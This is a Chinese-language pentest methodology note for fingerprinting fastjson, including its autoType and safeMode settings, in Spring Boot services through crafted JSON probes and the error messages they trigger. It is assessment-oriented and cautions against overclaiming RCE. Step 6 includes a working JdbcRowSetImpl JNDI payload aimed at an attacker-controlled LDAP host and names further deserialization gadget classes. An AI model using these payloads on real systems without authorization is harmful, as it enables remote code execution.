# 目标
在不看源码的情况下判定 Spring Boot 服务是否使用 fastjson、是否开启 autoType/safeMode。

## 步骤
1) 找「body 在鉴权之前被解析」的端点：无 token 发合法 JSON 得到业务/鉴权码（如 10046 Sign failed / 10002），发 `{bad` 或 `{"@type":"aaa.bbb.CccNotExist"}` 却得到解析异常 ⇒ 解析先于鉴权，异常可观测。
2) 用不存在的类名探测 autoType：
   - `{"@type":"aaa.bbb.CccNotExist"}`
   - fastjson 未开 safeMode（autoType off）→ 异常文本含 `autoType is not support. aaa.bbb.CccNotExist`
   - fastjson safeMode=true → `safeMode not support autoType : aaa.bbb.CccNotExist`（fastjson ParserConfig 专有串，即坐实 fastjson）
   - 无异常、按普通未知字段忽略（返回业务码）→ 不是 fastjson 特殊键路径（可能 Jackson/Gson 或 fastjson 开了 DisableSpecialKeyDetect）
3) 区分内置映射（safeMode 下仍可加载）：
   - `{"@type":"java.util.HashMap"}` / `{"@type":"java.util.LinkedHashMap"}` / `{"@type":"com.alibaba.fastjson.JSONObject"}` → 解析通过（业务码）
   - 其它 `{"@type":"java.util.TreeMap"/"java.util.ArrayList"/"java.util.Date"/"java.net.URL"}` → safeMode 拦下
   ⇒ 可达类型集合只有 Map 容器类，无 gadget 价值。
4) 若声明参数类型是 HashMap（而非 Map/Object），非 HashMap 子类会先撞 assignability 报错（表现为 `type not match` 或自定义参数错误码），此时只有 HashMap/LinkedHashMap 通过。
5) 确认 Jackson 多态未开：`{"@class":"..."}` 被当未知字段忽略、数组型 `["gadget",{...}]` 不触发 ⇒ 无 default typing。
6) JNDI 验证：仍应发 `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://<自控>:1389/x","autoCommit":true}` 与 JtaTransactionManager/JndiObjectFactoryBean/JndiConverter/HikariDataSource/c3p0 等，同时自控监听做正控自测；若在 safeMode 阶段即抛异常（未实例化），则无回连不代表出网受限。

## 其它 fastjson 语法指纹
单引号 key/value、尾逗号、NaN、`/*注释*/`、`01`、`1.`、`+1`、裸 `undefined` 被接受；无引号键被拒；`$ref` 无特殊语义（Jackson/Gson 对照可排除）。

## 结论口径
safeMode=true ⇒ autoType 不可用（除非版本存在 safeMode 绕过 CVE），不能仅凭「fastjson 存在」报 RCE；只有拿到目标侧 OOB 回连或非 HashMap 类解析通过才升级为 deserialization finding。